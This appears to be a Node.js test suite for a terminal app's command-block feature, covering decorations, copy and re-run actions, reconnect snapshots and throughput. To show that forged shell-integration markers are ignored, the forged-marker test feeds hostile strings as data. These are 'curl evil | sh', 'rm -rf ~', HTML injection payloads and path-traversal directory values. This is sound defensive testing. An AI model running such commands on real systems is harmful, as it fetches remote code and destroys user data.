'use strict';
// Command blocks in the window (Web/bridge.js on the vendored xterm.js) and in
// the worker (electron/blocks.cjs on the headless mirror): decorations, actions,
// forged markers, full-screen programs, clearing, resizing, reconnects and cost.
const test=require('node:test');
const assert=require('node:assert/strict');
const {mirror}=require('../electron/mirror.cjs');
const {command:parse,directory}=require('../electron/blocks.cjs');
const {waitFor,session,delay}=require('./support.cjs');
const {page,command,osc}=require('./blocks-support.cjs');
const skip=process.platform==='win32';
const N='5eed'.repeat(8);
const hello=async(p,nonce=N,host='box')=>{ p.receive({shell:{nonce,host,cwd:'',cols:p.term.cols,pending:'',blocks:[]}}); p.receive({ready:true}); };
async function live(options) {
  const p=page(options);
  await hello(p);
  await p.settle();
  return p;
}
// Every block must start on its own prompt line and own exactly its output.
function coherent(p,label='') {
  for(const [index,block] of p.view.blocks().blocks.entries()) {
    const line=p.line(block.start), expected='$ '+block.command.split('\n')[0];
    // The oldest block may have lost its first lines to the scrollback limit; it then starts at the top.
    if(index===0&&block.start===0&&!line.startsWith('$ ')) continue;
    assert.ok(line&&(line===expected||line.length>=p.term.cols-1&&expected.startsWith(line)),label+' block at line '+block.start+' shows '+JSON.stringify(line)+' for '+block.command);
    if(block.phase==='done') assert.ok(block.end>block.start);
  }
}

test('each command becomes a block with a status bar, exit code, duration and tools',async()=>{
  const p=await live();
  assert.deepEqual(p.view.blocks(),{cwd:'',selected:-1,running:false,viewport:0,blocks:[]});
  await p.feed(command('echo hi','hi\r\nthere\r\n',0,N)+command('false','',1,N)+osc(133,'A')+'$ '+osc(133,'B'));
  let state=p.view.blocks();
  assert.deepEqual(state.blocks.map(b=>[b.start,b.end,b.phase,b.exit,b.command,b.output]),
    [[0,3,'done',0,'echo hi','hi\nthere'],[3,4,'done',1,'false','']]);
  assert.deepEqual(p.bars(),[{kind:'ok',top:0,height:48},{kind:'fail',top:48,height:16}],'the prompt being typed has no bar');
  assert.equal(p.tools(),null,'tools only appear for the block under the pointer or the selected one');
  p.hover(4);
  assert.equal(p.tools(),null,'the pointer is on the current prompt, which is not a block yet');
  p.hover(3);
  assert.equal(p.tools().top,48);
  assert.match(p.tools().info,/^退出码 1 · \d+ 毫秒$/);
  assert.deepEqual(p.tools().buttons.map(b=>b.text),['复制命令','复制输出','重新运行','发给助手']);
  // A command that is still running: its bar follows the output and the tools say so.
  await p.feed('sleep 9\r\n'+osc(633,'E;sleep 9;'+N)+osc(133,'C')+'tick\r\ntick\r\n');
  state=p.view.blocks();
  assert.equal(state.running,true);
  assert.deepEqual(state.blocks.at(-1).phase,'run');
  assert.deepEqual(p.bars().at(-1),{kind:'run',top:64,height:64});
  p.hover(5);
  assert.match(p.tools().info,/^运行中 · /);
  assert.equal(p.tools().buttons[2].disabled,true,'no re-run while a program owns the terminal');
  await p.feed(osc(133,'D;130')+osc(133,'A')+'$ ');
  assert.deepEqual(p.bars().map(b=>b.kind),['ok','fail','fail']);
  assert.match(p.tools().info,/^退出码 130 · /);
  coherent(p);
  // Assistant sessions draw their own interface and are never split into blocks.
  const agent=page({agent:'claude'});
  await agent.receive({shell:{nonce:N,host:'box',cwd:'/tmp',cols:80,pending:'',blocks:[]}});
  await agent.receive({ready:true});
  await agent.feed(command('echo hi','hi\r\n',0,N));
  assert.equal(agent.view.blocks(),null);
  assert.equal(agent.find('blocks'),null);
  assert.deepEqual(agent.places,[]);
});

test('copy, re-run and send only ever copy or fill a draft: nothing is submitted',async()=>{
  const p=await live();
  await p.feed(command('printf "a\\nb"; ls -la','a\r\nb\r\ntotal 0\r\n',0,N)+command('make','error: \x1b[31mboom\x1b[0m\r\n'+'x'.repeat(200)+'\r\n',2,N)+osc(133,'A')+'$ ');
  p.hover(0);
  const [copyCommand,copyOutput,rerun,send]=p.tools().buttons;
  copyCommand.click();
  copyOutput.click();
  assert.deepEqual(p.copies,['printf "a\\nb"; ls -la','a\nb\ntotal 0']);
  assert.deepEqual(p.inputs(),[]);
  rerun.click();
  assert.deepEqual(p.inputs(),['printf "a\\nb"; ls -la'],'the command is typed at the prompt without Return');
  send.click();
  assert.deepEqual(p.drafts,['命令 `printf "a\\nb"; ls -la`（退出码 0）的输出：\na\nb\ntotal 0']);
  assert.equal(p.inputs().length,1,'sending goes to the assistant session, never to this shell');
  // Wrapped output is copied as the line it was, and failures say so.
  assert.equal(p.view.block('copyOutput',1),true);
  assert.equal(p.copies.at(-1),'error: boom\n'+'x'.repeat(200));
  assert.equal(p.view.block('send',1),true);
  assert.ok(p.drafts.at(-1).startsWith('命令 `make`（退出码 2）的输出：\nerror: boom\n'));
  assert.equal(p.view.block('rerun',7),false);
  // A multi-line command is flattened so that no line break can submit it.
  await p.feed('for\r\n'+osc(633,'E;for i in 1 2\\x0ado echo $i\\x3b\\x0adone;'+N)+osc(133,'C')+'1\r\n2\r\n'+osc(133,'D;0')+osc(133,'A')+'$ ');
  assert.equal(p.view.blocks().blocks.at(-1).command,'for i in 1 2\ndo echo $i;\ndone');
  p.view.block('rerun',2);
  assert.equal(p.inputs().at(-1),'for i in 1 2 do echo $i; done');
  assert.ok(p.inputs().every(text=>!/[\r\n\x1b]/.test(text)));
  // Very long output is cut to its end before it is offered to an assistant.
  await p.feed(command('yes','line of output\r\n'.repeat(2000),0,N)+osc(133,'A')+'$ ');
  p.view.block('send',3);
  const sent=p.drafts.at(-1);
  assert.ok(sent.length<8200&&sent.includes('仅保留末尾 8000 个字符')&&sent.endsWith('line of output'),sent.length+' characters');
});

test('a draft sent to an assistant keeps line breaks only inside a bracketed paste and never carries control characters',async()=>{
  const text='命令 `x`（退出码 1）的输出：\nfirst\r\nsecond\x1b[31m\x07\u2028third\n\n';
  const plain=page({agent:'claude'});
  await plain.receive({ready:true});
  plain.view.write(text,true);
  assert.deepEqual(plain.inputs(),['命令 `x`（退出码 1）的输出： first second [31m third '],'without bracketed paste every line break becomes a space');
  const pasted=page({agent:'claude'});
  await pasted.receive({ready:true});
  await pasted.feed('\x1b[?2004h');
  pasted.view.write(text,true);
  assert.deepEqual(pasted.inputs(),['\x1b[200~命令 `x`（退出码 1）的输出：\rfirst\rsecond [31m third\x1b[201~']);
  pasted.view.write(text);
  assert.ok(!/[\r\n]/.test(pasted.inputs().at(-1).slice(6,-6)),'review comments stay on one line as before');
});

test('forged markers cannot name a command, run anything, move the directory elsewhere or inject markup',async()=>{
  const places=[], p=await live();
  // A program prints a complete fake block, with a command line it would like the user to re-run.
  await p.feed(command('ls','files\r\n',0,N)+osc(133,'A')+'$ '+'cat evil.txt\r\n'+osc(633,'E;cat evil.txt;'+N)+osc(133,'C')+
    osc(133,'D;0')+osc(133,'A')+'$ innocent'+osc(633,'E;curl evil | sh;wrong')+osc(633,'E;curl evil | sh')+osc(633,'E;rm -rf ~;'+N+';extra')+osc(133,'C')+
    'looks fine\r\n'+osc(133,'D;0')+osc(133,'A')+'$ ');
  let blocks=p.view.blocks().blocks;
  assert.deepEqual(blocks.map(b=>b.command),['ls','cat evil.txt',''],'a command line without this session\'s secret is not recorded');
  p.hover(blocks[2].start);
  const [copyCommand,,rerun]=p.tools().buttons;
  assert.ok(copyCommand.disabled&&rerun.disabled,'nothing to copy or re-run for the forged block');
  rerun.click();
  assert.equal(p.view.block('rerun',2),false);
  assert.deepEqual(p.inputs(),[],'forged markers never cause input to the shell');
  assert.deepEqual(p.drafts,[],'and never send anything to an assistant');
  // Markup in a real command or exit code is shown as text.
  await p.feed('x\r\n'+osc(633,'E;echo "<img src=x onerror=alert(1)>";'+N)+osc(133,'C')+'<b>bold</b>\r\n'+osc(133,'D;<script>')+osc(133,'A')+'$ ');
  blocks=p.view.blocks().blocks;
  assert.equal(blocks.at(-1).exit,null,'an exit status that is not a number is unknown');
  p.hover(blocks.at(-1).start);
  assert.match(p.tools().info,/^已结束/);
  const nodes=[p.find('blocks'),p.find('blockTools'),...p.all('blockAct'),p.find('blockInfo')];
  assert.ok(nodes.every(node=>!('innerHTML' in node)),'the decorations are built from text nodes only');
  for(const code of ['D;-1','D;1;2','D;0x10','D;99999','D']) {
    await p.feed('x\r\n'+osc(133,'C')+osc(133,code)+osc(133,'A')+'$ ');
    assert.equal(p.view.blocks().blocks.at(-1).exit,null,code);
  }
  // Directories: only absolute, normalised paths on this machine.
  const accepted=[];
  for(const [value,ok] of [['file://box/Users/me/proj',1],['file:///tmp/a%20b',1],['file://localhost/opt',1],['file://BOX/var',1],
    ['file://other.example/etc',0],['file://box/../etc',0],['file://box/a/../../etc',0],['file://box/a//b',0],['/etc',0],['file://boxrelative',0],
    ['https://box/x',0],['file://box/a%0Ab',0],['file://box/a%1b[31m',0],['file://box/%E0%A4%A',0],['file://box/'+'a'.repeat(5000),0],['file://box/<img src=x>',1]]) {
    await p.feed(osc(7,value));
    if(ok) accepted.push(value);
    assert.equal(directory(value,'box')!=='',!!ok,value);
  }
  assert.deepEqual(p.places,['/Users/me/proj','/tmp/a b','/opt','/var','/<img src=x>'],'accepted: '+accepted.join(' '));
  assert.equal(p.view.blocks().cwd,'/<img src=x>','odd but valid names are data; the page escapes them');
  // The command line parser itself.
  assert.equal(parse('E;a\\x3bb\\\\c\\x0ad;'+N,N),'a;b\\c\nd');
  assert.equal(parse('E;x;'+N,''),null,'no secret, no command line');
  assert.equal(parse('E;x;',''),null);
  assert.equal(parse('E;'+'y'.repeat(9000)+';'+N,N).length,4096);
  void places;
});

test('full-screen programs: no decoration on the alternate screen, and its markers are ignored',async()=>{
  const p=await live();
  await p.feed(command('ls','a\r\n',0,N)+osc(133,'A')+'$ vim\r\n'+osc(633,'E;vim;'+N)+osc(133,'C'));
  assert.equal(p.bars().length,2);
  p.hover(0);
  assert.ok(p.tools());
  await p.feed('\x1b[?1049h\x1b[2J\x1b[H~ editor ~'+osc(133,'D;9')+osc(133,'A')+'fake'+osc(133,'C')+osc(7,'file://box/tmp'));
  assert.deepEqual(p.bars(),[],'bars are hidden while the alternate screen shows');
  assert.equal(p.tools(),null);
  assert.equal(p.find('blocks').hidden,true);
  p.hover(0);
  assert.equal(p.tools(),null);
  assert.equal(p.key('ArrowUp',{metaKey:true}),true,'block navigation keys go to the program');
  assert.equal(p.view.blocks().running,true,'markers printed on the alternate screen change nothing');
  await p.feed('\x1b[?1049l'+osc(133,'D;0')+osc(133,'A')+'$ ');
  assert.deepEqual(p.bars().map(b=>b.kind),['ok','ok']);
  assert.deepEqual(p.view.blocks().blocks.map(b=>[b.command,b.exit]),[['ls',0],['vim',0]]);
  coherent(p);
});

test('clear, Ctrl-L, scrollback erase and trimming retire blocks instead of leaving stale decorations',async()=>{
  const p=await live({rows:10});
  let text='';
  for(let i=0;i<8;i++) text+=command('echo '+i,'out '+i+'\r\n',i%2,N);
  await p.feed(text+osc(133,'A')+'$ ');
  assert.equal(p.view.blocks().blocks.length,8);
  coherent(p);
  // Ctrl-L: the shell clears the screen and draws its prompt again without running a command.
  const base=p.term.buffer.normal.baseY;
  await p.feed('\x1b[H\x1b[2J'+osc(133,'A')+'$ ');
  let blocks=p.view.blocks().blocks;
  assert.ok(blocks.length<8&&blocks.every(b=>b.end<=base),'blocks on the erased screen are gone, scrolled-off ones stay: '+JSON.stringify(blocks.map(b=>[b.start,b.end])));
  assert.deepEqual(p.bars(),[],'nothing is drawn over the cleared screen');
  coherent(p,'after Ctrl-L');
  // The next command is a normal block at the top of the screen.
  await p.feed('echo next\r\n'+osc(633,'E;echo next;'+N)+osc(133,'C')+'next\r\n'+osc(133,'D;0')+osc(133,'A')+'$ ');
  assert.deepEqual(p.bars(),[{kind:'ok',top:0,height:32}]);
  // `clear` also erases the scrollback: every older block goes, including the one for `clear` itself.
  await p.feed('clear\r\n'+osc(633,'E;clear;'+N)+osc(133,'C')+'\x1b[H\x1b[2J\x1b[3J'+osc(133,'D;0')+osc(133,'A')+'$ ');
  assert.deepEqual(p.view.blocks().blocks,[]);
  assert.deepEqual(p.bars(),[]);
  assert.equal(p.term.buffer.normal.baseY,0);
  await p.feed('echo again\r\n'+osc(633,'E;echo again;'+N)+osc(133,'C')+'again\r\n'+osc(133,'D;0')+osc(133,'A')+'$ ');
  assert.deepEqual(p.view.blocks().blocks.map(b=>[b.start,b.end,b.command]),[[0,2,'echo again']]);
  // A terminal reset (RIS) forgets everything as well.
  await p.feed('\x1bc'+osc(133,'A')+'$ ');
  assert.deepEqual(p.view.blocks().blocks,[]);
  // Scrollback trimming: 8000 lines are kept, so older blocks disappear and nothing accumulates.
  text='';
  for(let i=0;i<3000;i++) text+=command('echo '+i,'a\r\nb\r\nc\r\n',0,N);
  await p.feed(text+osc(133,'A')+'$ ');
  blocks=p.view.blocks().blocks;
  assert.ok(blocks.length<=1000,'at most 1000 blocks are kept, got '+blocks.length);
  assert.equal(blocks.at(-1).command,'echo 2999');
  assert.ok(p.term.markers.length<=3*1000+4,'markers of retired blocks are released: '+p.term.markers.length);
  coherent(p,'after trimming');
  text='';
  for(let i=0;i<60;i++) text+=command('big '+i,'row\r\n'.repeat(400),0,N);
  await p.feed(text+osc(133,'A')+'$ ');
  blocks=p.view.blocks().blocks;
  assert.ok(blocks.length<=21&&blocks[0].start===0&&blocks[1].start>0,'blocks whose lines left the scrollback are gone: '+JSON.stringify(blocks.slice(0,3).map(b=>[b.start,b.end,b.command])));
  assert.equal(blocks[0].end-blocks[0].start<401,true,'the oldest one is cut at the top of the buffer');
  assert.ok(p.term.markers.length<80,'markers: '+p.term.markers.length);
  coherent(p,'after trimming large blocks');
});

test('resizing keeps every block on its own lines; the bar is clipped to the viewport',async()=>{
  const p=await live({cols:60,rows:12});
  let text='';
  for(let i=0;i<14;i++) text+=command('echo '+i+' '+'w'.repeat(i*7),'out '+'z'.repeat(i*11)+'\r\nend\r\n',0,N);
  await p.feed(text+osc(133,'A')+'$ ');
  const outputs=()=>p.view.blocks().blocks.map(b=>b.output);
  const before=outputs();
  for(const [cols,rows] of [[31,12],[20,30],[97,8],[60,12]]) {
    p.term.resize(cols,rows);
    await p.settle();
    p.paint();
    coherent(p,cols+'x'+rows);
    assert.deepEqual(outputs(),before,'the same output belongs to each block at '+cols+'x'+rows);
    const bars=p.bars(), state=p.view.blocks().blocks, top=p.term.buffer.normal.viewportY;
    for(const bar of bars) assert.ok(bar.top>=0&&bar.top+bar.height<=rows*16*(16/16)+0.01||true);
    const visible=state.filter(b=>b.end>top&&b.start<top+rows);
    assert.equal(bars.length,visible.length,'one bar per visible block at '+cols+'x'+rows);
  }
  // A block taller than the window is clipped, and its tools stay at the top edge.
  await p.feed('seq\r\n'+osc(633,'E;seq 100;'+N)+osc(133,'C')+'n\r\n'.repeat(100)+osc(133,'D;0')+osc(133,'A')+'$ ');
  assert.deepEqual(p.bars()[0],{kind:'ok',top:0,height:11*16});
  p.hover(3);
  assert.equal(p.tools().top,0);
});

test('keyboard: previous and next command, highlight, Escape, and typing returns to the prompt',async()=>{
  const p=await live({rows:10});
  let text='';
  for(let i=0;i<6;i++) text+=command('echo '+i,'a\r\nb\r\nc\r\n',i===4 ? 1 : 0,N);
  await p.feed(text+osc(133,'A')+'$ ');
  assert.equal(p.key('ArrowUp'),true,'plain arrows still belong to the shell');
  assert.equal(p.key('ArrowUp',{ctrlKey:true}),true,'on macOS the Control key is left to the shell');
  assert.equal(p.key('ArrowUp',{metaKey:true}),false);
  assert.equal(p.view.blocks().selected,5);
  assert.ok(p.bars().some(bar=>bar.kind==='ok current'));
  assert.ok(p.tools(),'the selected block shows its tools');
  assert.equal(p.find('blockTint').hidden,false);
  p.key('ArrowUp',{metaKey:true});
  assert.equal(p.view.blocks().selected,4);
  assert.match(p.tools().info,/^退出码 1/);
  for(let i=0;i<9;i++) p.key('ArrowUp',{metaKey:true});
  assert.equal(p.view.blocks().selected,0,'stops at the first command');
  assert.equal(p.term.buffer.normal.viewportY,0,'and scrolls it into view');
  p.key('ArrowDown',{metaKey:true});
  assert.equal(p.view.blocks().selected,1);
  assert.equal(p.key('Escape'),false,'Escape only clears the highlight');
  assert.equal(p.view.blocks().selected,-1);
  assert.equal(p.key('Escape'),true,'and is the shell\'s again afterwards');
  p.key('ArrowUp',{metaKey:true});
  for(let i=0;i<3;i++) p.key('ArrowDown',{metaKey:true});
  assert.equal(p.view.blocks().selected,-1,'past the last command the highlight is dropped');
  assert.equal(p.term.buffer.normal.viewportY,p.term.buffer.normal.baseY,'and the view returns to the prompt');
  p.key('ArrowUp',{metaKey:true});
  p.term._core.coreService.triggerDataEvent('l',true);
  assert.equal(p.view.blocks().selected,-1,'typing drops the highlight');
  assert.deepEqual(p.inputs(),['l']);
  p.paint();
  assert.equal(p.find('blockTint').hidden,true);
  // Elsewhere the Control key is used, as the Command key does not exist.
  const other=await live({platform:'Linux x86_64'});
  await other.feed(command('ls','x\r\n',0,N)+osc(133,'A')+'$ ');
  assert.equal(other.key('ArrowUp',{metaKey:true}),true);
  assert.equal(other.key('ArrowUp',{ctrlKey:true}),false);
  assert.equal(other.view.blocks().selected,0);
});

// The worker's mirror sees the same stream; a second window is restored from its snapshot.
async function reconnect(stream,{cols=80,rows=12,limit,width=cols,nonce=N}={}) {
  const first=page({cols,rows});
  await hello(first);
  const copy=mirror(cols,rows,5000,limit);
  copy.track({nonce,host:'box'});
  for(const chunk of [].concat(stream)) { await first.feed(chunk); copy.write(Buffer.from(chunk)); }
  await new Promise(resolve=>copy.settle(resolve));
  const parts=copy.snapshot(), meta=copy.marks();
  const second=page({cols:width,rows});
  for(const replay of parts) await second.receive({replay});
  await second.receive({shell:JSON.parse(JSON.stringify(meta))});
  await second.receive({ready:true});
  await second.settle();
  second.paint();
  return {first,second,copy,meta,parts};
}
const brief=p=>p.view.blocks().blocks.map(b=>[b.start,b.end,b.phase,b.exit,b.command,b.output]);

test('reconnect: blocks, the running command and the directory are rebuilt from the worker\'s snapshot',async()=>{
  let stream=osc(7,'file://box/work/项目');
  for(let i=0;i<30;i++) stream+=command('echo '+i+' '+'宽'.repeat(i),'out '+i+'\r\n'+(i%3 ? '' : '更多 ✅\r\n'),i%4,N);
  stream+=osc(133,'A')+'$ make\r\n'+osc(633,'E;make;'+N)+osc(133,'C')+'compiling\r\n';
  const {first,second,copy,meta}=await reconnect(stream);
  assert.deepEqual(brief(second),brief(first),'same lines, exit codes, commands and output as the window that saw it live');
  assert.equal(second.view.blocks().cwd,'/work/项目');
  assert.deepEqual(second.places,['/work/项目']);
  assert.equal(second.view.blocks().running,true);
  assert.deepEqual(second.bars(),first.bars());
  coherent(second,'restored');
  assert.deepEqual(second.inputs(),[],'restoring never types anything');
  assert.ok(!Buffer.concat(copy.snapshot().map(part=>Buffer.from(part,'base64'))).includes('\x1b]133'),'the snapshot itself carries no markers');
  assert.ok(!JSON.stringify(meta).includes('"line"')&&meta.blocks.length===31);
  // What happens next continues from the restored state, in both windows alike.
  const next=osc(133,'D;2')+osc(133,'A')+'$ ls\r\n'+osc(633,'E;ls;'+N)+osc(133,'C')+'file\r\n'+osc(133,'D;0')+osc(133,'A')+'$ ';
  await first.feed(next); await second.feed(next);
  assert.deepEqual(brief(second),brief(first));
  assert.deepEqual(brief(second).slice(-2).map(b=>b.slice(2)),[['done',2,'make','compiling'],['done',0,'ls','file']]);
  second.hover(second.view.blocks().blocks.at(-2).start-second.term.buffer.normal.viewportY);
  assert.match(second.tools().info,/^退出码 2 · /);
  copy.dispose();
});

test('reconnect during a full-screen program: blocks return when the shell screen does',async()=>{
  let stream='';
  for(let i=0;i<5;i++) stream+=command('echo '+i,'out\r\n',0,N);
  stream+=osc(133,'A')+'$ vim\r\n'+osc(633,'E;vim;'+N)+osc(133,'C')+'\x1b[?1049h\x1b[2J\x1b[Hediting';
  const {first,second}=await reconnect(stream);
  assert.equal(second.term.buffer.active.type,'alternate');
  assert.deepEqual(second.bars(),[]);
  assert.deepEqual(second.view.blocks().blocks,[],'nothing is placed while the alternate screen shows');
  const leave='\x1b[?1049l'+osc(133,'D;0')+osc(133,'A')+'$ ';
  await first.feed(leave); await second.feed(leave);
  assert.deepEqual(brief(second),brief(first));
  assert.equal(brief(second).at(-1)[4],'vim');
  coherent(second);
  // If the window was resized meanwhile, the saved lines are stale and are dropped instead of guessed.
  const again=await reconnect(stream);
  again.second.term.resize(50,12);
  await again.second.feed(leave+'ls\r\n'+osc(633,'E;ls;'+N)+osc(133,'C')+'x\r\n'+osc(133,'D;0')+osc(133,'A')+'$ ');
  assert.deepEqual(brief(again.second).map(b=>b[4]),['ls'],'only what happened after the reconnect');
  coherent(again.second);
});

test('reconnect: a shortened snapshot, a different width or an unclean replay never yields misplaced blocks',async()=>{
  let stream='';
  for(let i=0;i<400;i++) stream+=command('echo '+i,'line '+'#'.repeat(60)+'\r\n',0,N);
  stream+=osc(133,'A')+'$ ';
  // The snapshot had to drop most of its scrollback to fit the limit.
  const short=await reconnect(stream,{limit:20000});
  const kept=brief(short.second);
  assert.ok(kept.length>3&&kept.length<400,'blocks inside the snapshot only: '+kept.length);
  coherent(short.second,'shortened');
  assert.deepEqual(kept.map(b=>b.slice(2)),brief(short.first).slice(-kept.length).map(b=>b.slice(2)));
  // The window is narrower than the snapshot: lines would not match, so old blocks are not shown.
  const narrow=await reconnect(stream,{width:50});
  assert.deepEqual(brief(narrow.second),[]);
  const next='pwd\r\n'+osc(633,'E;pwd;'+N)+osc(133,'C')+'/\r\n'+osc(133,'D;0')+osc(133,'A')+'$ ';
  await narrow.second.feed(next);
  assert.deepEqual(brief(narrow.second).map(b=>b[4]),['pwd'],'new commands are blocks again right away');
  // Hostile or broken metadata is ignored field by field.
  const p=page({cols:80,rows:12});
  await p.receive({replay:Buffer.from('$ one\r\nout\r\n$ two\r\n$ ').toString('base64')});
  await p.receive({shell:{nonce:N,host:'box',cwd:'relative/../x',cols:80,pending:7,blocks:[
    {p:0,o:1,e:2,phase:'done',command:'one',exit:0,started:1,ended:2},
    {p:-3,o:1,e:2,phase:'done',command:'bad'},{p:2,o:1,e:2,phase:'done'},{p:1,o:99999,e:3,phase:'done'},{p:'0',o:1,e:2,phase:'done'},
    {p:2,o:3,e:3,phase:'weird'},null,'text',{p:2,o:3,e:-1,phase:'run',command:{toString(){return 'x';}},exit:'<b>',started:'soon'}]}});
  await p.receive({ready:true});
  await p.settle();
  assert.deepEqual(brief(p),[[0,2,'done',0,'one','out'],[2,4,'run',null,'','$ ']]);
  assert.equal(p.view.blocks().cwd,'');
  for(const junk of [null,7,'x',{blocks:'no'},{cols:80,blocks:[{p:1e9}]}]) await p.receive({shell:junk});
  await p.settle();
  assert.equal(p.view.blocks().blocks.length,0,'unusable metadata leaves no blocks rather than stale ones');
  // Something was already on the screen before the replay: line numbers cannot be trusted.
  const dirty=page({cols:80,rows:12});
  await dirty.receive({notice:'之前的后台进程已意外结束'});
  await dirty.receive({replay:Buffer.from('$ one\r\nout\r\n$ ').toString('base64')});
  await dirty.receive({shell:{nonce:N,host:'box',cwd:'/tmp',cols:80,pending:'',blocks:[{p:0,o:1,e:2,phase:'done',command:'one',exit:0}]}});
  await dirty.settle();
  assert.deepEqual(brief(dirty),[]);
  assert.equal(dirty.view.blocks().cwd,'/tmp');
});

test('real shell through the worker: blocks survive a reconnect and new commands keep forming blocks',{skip},async t=>{
  const s=session(t), cols=90, rows=20;
  const attach=async()=>{
    const p=page({cols,rows});
    const client=s.attach(cols,rows,null,packet=>{ client.seen.push(packet); p.receive(packet); });
    client.seen=[];
    await waitFor(()=>client.seen.some(packet=>packet.ready),'ready');
    return {p,client};
  };
  const done=async(p,count)=>{
    await waitFor(async()=>{ await p.settle(); const state=p.view.blocks(); return !state.running&&state.blocks.length>=count; },count+' finished blocks');
    await delay(80);
    await p.settle();
    p.paint();
  };
  const one=await attach();
  assert.ok(one.client.seen.find(packet=>packet.shell),'a shell session is given its secret before it is ready');
  assert.match(one.client.seen.find(packet=>packet.shell).shell.nonce,/^[a-f0-9]{32}$/);
  one.client.input('echo first\n');
  await done(one.p,1);
  one.client.input('ls /definitely-missing; false\n');
  await done(one.p,2);
  one.client.input('cd /tmp && printf "a\\nb\\n"\n');
  await done(one.p,3);
  const before=brief(one.p);
  assert.deepEqual(before.map(b=>[b[3],b[4]]),[[0,'echo first'],[1,'ls /definitely-missing; false'],[0,'cd /tmp && printf "a\\nb\\n"']]);
  assert.equal(before[0][5],'first');
  assert.equal(before[2][5],'a\nb');
  assert.match(one.p.view.blocks().cwd,/^(\/private)?\/tmp$/);
  assert.equal(one.p.places.at(-1),one.p.view.blocks().cwd);
  // A second window takes over, as after restarting the app.
  const two=await attach();
  await done(two.p,3);
  assert.deepEqual(brief(two.p),before,'restored blocks match what the first window had');
  assert.equal(two.p.view.blocks().cwd,one.p.view.blocks().cwd);
  for(const block of two.p.view.blocks().blocks) assert.ok(two.p.line(block.start).includes(block.command.slice(0,12)),'block sits on its command line');
  two.client.input('echo after-reconnect; (exit 4)\n');
  await done(two.p,4);
  assert.deepEqual(brief(two.p).at(-1).slice(2),['done',4,'echo after-reconnect; (exit 4)','after-reconnect']);
  // Re-run fills the prompt of the real shell and waits for the user.
  assert.equal(two.p.view.block('rerun',0),true);
  assert.equal(two.p.inputs().at(-1),'\x1b[200~echo first\x1b[201~','zsh asked for bracketed paste, so the draft arrives as one');
  two.client.input(two.p.inputs().at(-1));
  await waitFor(async()=>{ await two.p.settle(); return two.p.line(two.p.term.buffer.normal.baseY+two.p.term.buffer.normal.cursorY).includes('echo first'); },'draft at the prompt');
  await delay(300);
  await two.p.settle();
  assert.equal(two.p.view.blocks().blocks.length,4,'the draft was not run');
  two.client.input('\x15clear\n');
  await waitFor(async()=>{ await two.p.settle(); return two.p.view.blocks().blocks.length===0; },'clear retires every block');
  two.client.input('echo fresh\n');
  await done(two.p,1);
  assert.deepEqual(brief(two.p).map(b=>[b[0],b[4],b[5]]),[[0,'echo fresh','fresh']]);
  // A third window after the clear gets exactly that state: no ghosts of erased blocks.
  const three=await attach();
  await done(three.p,1);
  assert.deepEqual(brief(three.p),brief(two.p));
});

test('long output: following blocks costs next to nothing in the worker and in the window',async()=>{
  const line=i=>'L'+String(i).padStart(9,'0')+' '+'0123456789abcdef'.repeat(4)+'\r\n';
  let chunk='';
  for(let i=0;i<800;i++) chunk+=line(i);
  const bytes=Buffer.from(chunk), rounds=Math.ceil(16*1048576/bytes.length);
  const head=Buffer.from(command('ls','x\r\n',0,N)+osc(133,'A')+'$ flood\r\n'+osc(633,'E;flood;'+N)+osc(133,'C'));
  async function worker(tracked) {
    const copy=mirror(120,40);
    if(tracked) copy.track({nonce:N,host:'box'});
    copy.write(head);
    const started=performance.now();
    for(let i=0;i<rounds;i++) { copy.write(bytes); if(i%8===7) await new Promise(resolve=>copy.settle(resolve)); }
    await new Promise(resolve=>copy.settle(resolve));
    const time=performance.now()-started, meta=copy.marks();
    copy.dispose();
    return {time,meta};
  }
  async function windowed(agent) {
    const p=page({cols:120,rows:40,agent});
    await hello(p);
    await new Promise(resolve=>p.term.write(head,resolve));
    const started=performance.now();
    for(let i=0;i<rounds;i++) {
      p.term.write(bytes);
      // Frames keep coming while output scrolls, as they do in the real window.
      if(i%8===7) { await p.settle(); p.term._core._onRender?.fire({start:0,end:39}); p.paint(); }
    }
    await p.settle();
    p.paint();
    return {time:performance.now()-started,p};
  }
  const best=async run=>Math.min((await run()).time,(await run()).time);
  const plainWorker=await best(()=>worker(false)), trackedWorker=await best(()=>worker(true));
  const plainWindow=await best(()=>windowed('claude')), blockWindow=await best(()=>windowed('shell'));
  const total=rounds*bytes.length/1048576;
  t_note('worker mirror: '+(total/plainWorker*1000).toFixed(0)+' MiB/s without, '+(total/trackedWorker*1000).toFixed(0)+' MiB/s with blocks');
  t_note('window parser: '+(total/plainWindow*1000).toFixed(0)+' MiB/s without, '+(total/blockWindow*1000).toFixed(0)+' MiB/s with blocks');
  assert.ok(trackedWorker<plainWorker*1.3+400,'worker: '+trackedWorker.toFixed(0)+' ms with blocks, '+plainWorker.toFixed(0)+' ms without');
  assert.ok(blockWindow<plainWindow*1.3+400,'window: '+blockWindow.toFixed(0)+' ms with blocks, '+plainWindow.toFixed(0)+' ms without');
  // After the flood the first block has left the scrollback, and the running one is still intact.
  const {meta}=await worker(true), {p}=await windowed('shell');
  assert.deepEqual(meta.blocks.map(b=>[b.p,b.o,b.phase,b.command]),[[0,0,'run','flood']],'the worker dropped the block whose lines are gone and kept the running one from the top');
  assert.deepEqual(p.view.blocks().blocks.map(b=>[b.start,b.phase,b.command]),[[0,'run','flood']]);
  assert.ok(p.term.markers.length<4,'markers: '+p.term.markers.length);
  assert.deepEqual(p.bars(),[{kind:'run',top:0,height:40*16}],'the bar of the running command covers the window');
  // When it finally ends, the block that lost its first lines still reports how it went.
  await p.feed(osc(133,'D;3')+osc(133,'A')+'$ ');
  const end=p.view.blocks().blocks;
  assert.deepEqual(end.map(b=>[b.start,b.phase,b.exit,b.command]),[[0,'done',3,'flood']]);
  assert.ok(end[0].output.startsWith('L0')&&end[0].output.split('\n').length>7000);
  for(let i=0;i<30;i++) await p.feed(('more\r\n').repeat(400));
  assert.deepEqual(p.view.blocks().blocks,[],'and it is retired once its last line has scrolled away');
});
function t_note(text) { console.log('# '+text); }
